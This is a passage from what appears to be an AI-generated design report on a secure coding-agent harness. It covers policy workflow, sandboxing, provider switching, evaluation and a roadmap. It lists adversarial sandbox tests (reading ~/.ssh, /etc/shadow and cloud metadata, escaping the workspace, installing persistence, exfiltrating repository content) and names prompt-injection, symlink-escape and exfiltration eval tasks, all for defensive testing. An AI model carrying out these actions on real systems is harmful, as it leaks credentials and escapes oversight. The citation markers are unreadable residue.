    pre_plan: hooks/pre-plan.js

requires_approval:
  - filesystem.remove
  - network.new_domain
```

Important properties are provenance, pinned version/digest, explicit capabilities, isolation boundary, lifecycle hooks, trust classification and review status.

### A safe workflow primitive

Your “pre-modification / pre-design” idea should become a built-in workflow rather than merely a prompt.

```text
INSPECT
   ↓
PLAN
   ↓
POLICY CHECK
   ↓
OPTIONAL HUMAN APPROVAL
   ↓
PATCH
   ↓
FORMAT / STATIC CHECK
   ↓
TEST
   ↓
DIFF REVIEW
   ↓
CHECKPOINT
```

A skill may customize steps, but it must never bypass policy.

### Sandbox validation tests

Before calling the harness “secure,” create automated adversarial tests. Examples include attempts to:

```text
read ~/.ssh or cloud credentials
read /etc/shadow
write outside /workspace
follow a symlink from /workspace into host directories
connect to the public internet with network disabled
reach cloud metadata endpoints
spawn unbounded processes
consume disk until quota exhaustion
invoke mount/ptrace/privileged operations
access a container-engine socket
modify permission configuration
install persistence
upload repository content through an MCP server
read another task's workspace
```

Expected result: these actions should fail because of the technical boundary, not merely because the model declined.

## Target architecture and phased roadmap

### Recommended module boundaries

A concrete first-generation architecture could be:

```text
harness/
├─ apps/
│  ├─ cli/
│  └─ tui/
│
├─ packages/
│  ├─ core/
│  │  ├─ task-runtime/
│  │  ├─ events/
│  │  ├─ state/
│  │  └─ errors/
│  │
│  ├─ adapters/
│  │  ├─ codex/
│  │  ├─ claude-code/
│  │  ├─ openai/
│  │  ├─ anthropic/
│  │  ├─ openai-compatible/
│  │  ├─ ollama/
│  │  └─ local/
│  │
│  ├─ agent-loop/
│  │  ├─ planner/
│  │  ├─ context/
│  │  ├─ tools/
│  │  └─ budgets/
│  │
│  ├─ policy/
│  ├─ approvals/
│  ├─ workspace/
│  ├─ skills/
│  ├─ mcp/
│  ├─ telemetry/
│  ├─ evals/
│  └─ config/
│
├─ runners/
│  ├─ container-runner/
│  └─ broker-protocol/
│
├─ schemas/
│  ├─ events/
│  ├─ config/
│  └─ capabilities/
│
└─ tests/
   ├─ unit/
   ├─ integration/
   ├─ switching/
   ├─ sandbox/
   └─ evals/
```

The dependency rule should be:

```text
UI
 ↓
core orchestration
 ↓
abstract interfaces
 ↓
adapters / policy / state / workspace

Adapters MUST NOT directly depend on UI.
Tools MUST NOT directly bypass policy.
Models MUST NOT directly receive host credentials.
Plugins MUST NOT bypass the execution broker.
```

### Provider registry

Example:

```yaml
providers:
  codex:
    kind: external-agent
    adapter: codex-app-server

  claude:
    kind: external-agent
    adapter: claude-agent-sdk

  openai-api:
    kind: model-api
    adapter: openai

  anthropic-api:
    kind: model-api
    adapter: anthropic

  ollama-local:
    kind: model-api
    adapter: openai-compatible
    endpoint: http://127.0.0.1:11434/v1
    locality: local

routing:
  default: codex

  aliases:
    fast-local:
      provider: ollama-local
      model: qwen-coder

    review:
      provider: claude
```

Do not make the router silently choose cloud over local for sensitive tasks. Automatic fallback should obey data classification and user policy.

### State model

Start with SQLite. You do not need Redis, Kafka or a distributed event system for a single-machine harness.

Core tables can conceptually be:

```text
tasks
runs
events
checkpoints
approvals
providers
skills
tool_invocations
usage
evaluations
```

Use append-only events and derive current task state where practical.

### Normal workflow

```text
$ harness run "Fix failing authentication tests" --profile edit

1. Create disposable task worktree
2. Record baseline commit/hash
3. Select provider: codex
4. Agent inspects repository
5. Tool requests pass policy engine
6. Agent patches files
7. Tests execute in sandbox
8. Harness records diff + results
9. User reviews
10. Checkpoint / commit / export patch
```

### Mid-task switching

```text
Codex:
  "I changed auth/session.ts and two tests.
   One integration test still fails."

User:
  /switch claude

Harness:
  - stops Codex safely
  - creates checkpoint
  - gathers observable events
  - summarizes current state
  - includes current diff and failed test
  - filters context for target-provider policy
  - starts Claude
  - transfers write lease

Claude:
  receives task + current state, not Codex hidden reasoning
  continues from same worktree
```

The same mechanism works for:

```text
Claude → local model
local model → Codex
native OpenAI API loop → Claude Code
```

### Errors and failure recovery

Errors should be typed, not collapsed into “agent failed.”

```text
AdapterError
AuthenticationError
RateLimitError
ModelCapabilityError
ToolValidationError
PolicyDeniedError
ApprovalTimeoutError
SandboxViolationError
CommandTimeoutError
WorkspaceConflictError
ContextOverflowError
ProviderUnavailableError
BudgetExceededError
CancelledError
```

Retries should be appropriate to the error. A network timeout can be retried; a policy denial must not be repeatedly retried in disguised form.

### Evaluation suite

Create a small fixed corpus before adding lots of features. It should include tasks such as:

```text
inspect-only repository question
single-file bug fix
multi-file refactor
test failure diagnosis
new unit test
dependency-free code change
task requiring approved dependency installation
Codex → Claude switch mid-edit
Claude → local model switch
provider crash + resume
context overflow + handoff
malicious README prompt injection
symlink escape attempt
network exfiltration attempt
```

Measure:

| Metric | Why |
|---|---|
| Task success | Primary utility |
| Tests passed | Objective verification |
| Diff correctness | Avoids unnecessary edits |
| Switch success | Core product requirement |
| Recovery success | Reliability |
| Policy violation count | Security |
| Approval frequency | Usability |
| Wall-clock time | UX |
| Model/API cost | Economics |
| Tool-call count | Efficiency |
| Context/token use | Scalability |

### Implementation roadmap

The estimates below are **rough planning assumptions**, not promises. They assume one experienced full-time engineer, Linux as the first execution target, a local CLI/TUI rather than a production SaaS, and no enterprise identity/fleet-management requirements.

| Phase | Approximate scope | Acceptance criteria |
|---|---|---|
| **Foundation** | 1–2 weeks | Task schema, event schema, SQLite state, workspace abstraction, CLI, cancellation, structured logging |
| **Secure native MVP** | 2–4 additional weeks | Direct OpenAI/Anthropic model adapters, one local provider, file/search/patch/test tools, policy profiles, rootless container runner |
| **External-agent integration** | 2–4 additional weeks | Codex adapter using supported structured integration, Claude Agent SDK adapter, normalized events, cancellation/checkpointing |
| **Switching** | 1–2 additional weeks | Quiesce → checkpoint → handoff → resume between at least three runner types with no duplicate writes |
| **Security hardening** | 3–5 additional weeks | Egress control, secret separation, symlink/path defenses, adversarial sandbox suite, extension trust model |
| **Extensibility** | 3–5 additional weeks | Skill/plugin manifests, MCP client, version pinning, capability scopes, lifecycle hooks |
| **Productization** | later | TUI polish, daemon, IDE client, remote runners, stronger isolation, organization policy |

Under those assumptions, a serious secure beta is more plausibly an **8–12+ week engineering project** than a weekend wrapper. A minimal demonstrator can be built much sooner, but the difference is mostly security, recovery and interoperability—not basic model calls.

The first MVP should deliberately exclude:

```text
multi-agent swarms
autonomous production deployment
automatic cloud credential use
self-modifying policy
marketplace-style arbitrary plugins
distributed scheduling
long-term semantic memory
automatic provider choice based on opaque scoring
```

Those add complexity before your core abstractions have proved themselves.

## Future-proofing, glossary and reading path

### Seams for the eventual autonomous development ecosystem

Your long-term vision does not require building a multi-agent system now. It requires preserving the seams where one can be added later.

The most important future-facing seam is **verification**:

```text
Implementer agent
      ↓
workspace checkpoint
      ↓
independent verifier
      ↓
tests / static analysis / review
      ↓
accept or return defect
```

Anthropic's long-running work found that agents can prematurely consider tasks complete and that explicit end-to-end verification materially helps. citeturn149743search0

A later task graph could be:

```text
Epic
 ├─ inspect architecture
 ├─ change API
 │   ├─ implementation
 │   └─ tests
 ├─ change UI
 └─ integration verification
```

But initially, keep a **single active writer**. Multiple agents can later inspect or review in parallel, while only one obtains the workspace mutation lease.

Durable event state also prepares you for:

```text
task replay
independent reviewer agents
specialized test agents
failure diagnosis
cost-quality routing
automatic regression detection
long-running resumable tasks
governance/auditing
human approval checkpoints
```

Anthropic explicitly notes that whether specialized multi-agent architectures outperform a single general coding agent across long-running contexts remains an open research question, so there is no reason to prematurely commit your core architecture to a swarm model. citeturn149743search0

### Prediction versus near-term design

The **near-term facts** are that major coding agents now expose reusable programmatic/runtime surfaces; MCP provides a maturing interoperability standard; local OpenAI-compatible runtimes are widespread but semantically inconsistent; and agent sandbox/security remains an active engineering problem rather than a solved one. citeturn970444search0turn970444search6turn484238search0turn466706search1turn870430search3

The **reasonable prediction** is that the harness will become the stable asset while models rotate underneath it. Models, providers and coding agents will continue changing quickly; your task/event/policy/workspace abstractions can remain comparatively stable. This is the strongest reason to keep the provider registry at the edge and the execution/security/state systems at the center.

### Glossary

| Term | Meaning |
|---|---|
| **ACI** | Agent-Computer Interface: the tools and interaction format through which an agent operates a computer/software environment. |
| **Adapter** | Translation layer between your canonical harness contracts and a provider/agent-specific interface. |
| **Agent loop** | Repeated model-action-observation cycle. |
| **Broker** | Trusted mediator that performs operations on behalf of less-trusted components. |
| **Capability** | A permission or supported feature such as filesystem write, networking or tool calling. |
| **Checkpoint** | Recoverable snapshot of workspace/task state. |
| **Context** | Information currently exposed to the model. |
| **Egress** | Outbound network/data flow from the execution environment. |
| **Event log** | Append-only timeline of observable actions/results. |
| **Harness** | Execution and control infrastructure surrounding a model/agent. |
| **MCP** | Model Context Protocol, a standard for connecting AI hosts to external capabilities. |
| **Native loop** | Agent loop implemented by your harness rather than an external coding agent. |
| **Provider** | Service/runtime supplying a model or agent. |
| **Runner** | Component that executes one agent task. |
| **Sandbox** | Restricted environment used for potentially unsafe execution. |
| **Skill** | Packaged reusable instructions/resources/workflow behavior. |
| **Worktree** | Separate Git working directory linked to one repository; useful for isolated changes, not a security sandbox. |

### Reading path

| Priority | Source | Why read it |
|---|---|---|
| Start | OpenAI, **Codex as a platform: build on the open agent harness**, Aug. 19, 2026. citeturn970444search0 | Closest official description of the architecture you are trying to construct. |
| Start | Anthropic, **Building effective AI agents**, Dec. 2024. citeturn149743search1 | Good conceptual grounding in loops, workflows, ground truth and stopping conditions. |
| Start | SWE-agent paper, 2024. citeturn178509search5 | Explains why tool/interface design matters for software agents. |
| Next | Anthropic, **Effective harnesses for long-running agents**, Nov. 26, 2025. citeturn149743search2 | Durable progress, context windows and long-running software tasks. |
| Next | OpenAI, **Unlocking the Codex harness: how we built the App Server**, 2026. citeturn970444search2 | Useful model for separating runtime from clients. |
| Security | Anthropic, **How we built Claude Code auto mode**, Mar. 25, 2026. citeturn870430search0 | Concrete threat patterns and permission trade-offs. |
| Security | Docker rootless and seccomp documentation. citeturn970444search9turn970444search11 | Initial sandbox foundation. |
| Isolation | Firecracker documentation. citeturn466706search6 | Understand the stronger microVM tier. |
| Extensibility | MCP 2026-07-28 specification/security material. citeturn970444search6turn484238search1 | Tool/plugin protocol and authorization model. |
| Skills | MCP Skills security requirements. citeturn484238search2 | Important before allowing externally supplied skills. |
| Local models | Ollama, llama.cpp and vLLM serving documentation. citeturn484238search0turn466706search1turn466706search5 | Shows why capability negotiation is necessary. |
| Reference architecture | Cline CLI/SDK and OpenCode provider implementation. citeturn799560search31turn799560search1 | Concrete open-source examples of multi-surface and multi-provider design. |

### Actionable first build specification

The best first target is not “autonomous programmer.” It is:

```text
A local CLI harness that can:

1. create an isolated disposable Git workspace
2. run under one of four profiles:
      read-only / edit / test / network-approved
3. integrate:
      Codex through an official structured interface
      Claude through the Agent SDK
      one direct cloud model API
      one local OpenAI-compatible model
4. expose structured:
      list / search / read / patch / write /
      move / remove / exec / test / diff / checkpoint
5. route every sensitive action through policy
6. execute commands in a rootless, network-denied sandbox
7. record an append-only canonical event log
8. checkpoint before provider switches
9. transfer only portable observable state
10. resume on the second provider without losing or duplicating edits
11. show the final diff, test results and action history
12. roll back cleanly
```

Once that works reliably, the next layer is skills/MCP and stronger sandboxing—not multi-agent autonomy.

The central architecture can therefore be summarized as:

```text
                HUMAN CONTROL
                     │
             ┌───────▼───────┐
             │     TASK      │
             │  ORCHESTRATOR │
             └───────┬───────┘
                     │
       ┌─────────────┼──────────────┐
       │             │              │
       ▼             ▼              ▼
   POLICY          STATE         CONTEXT
       │             │              │
       └──────┬──────┴──────┬───────┘
              │             │
        ┌─────▼─────┐ ┌─────▼───────────────┐
        │ EXECUTION │ │   AGENT ADAPTERS    │
        │  BROKER   │ │ Codex / Claude Code │
        └─────┬─────┘ └─────┬───────────────┘
              │             │
              │      ┌──────▼───────────────┐
              │      │  NATIVE MODEL LOOP   │
              │      │ Cloud APIs / Local   │
              │      └──────┬───────────────┘
              │             │
              └──────┬──────┘
                     ▼
               CANONICAL EVENTS
                     │
                     ▼
             CHECKPOINT / VERIFY
                     │
                     ▼
             DIFF / TEST / REVIEW
```

That structure is small enough to build now, strong enough to secure incrementally, and deliberately shaped so that your future autonomous software-development ecosystem can grow **around** it rather than forcing you to replace its foundation.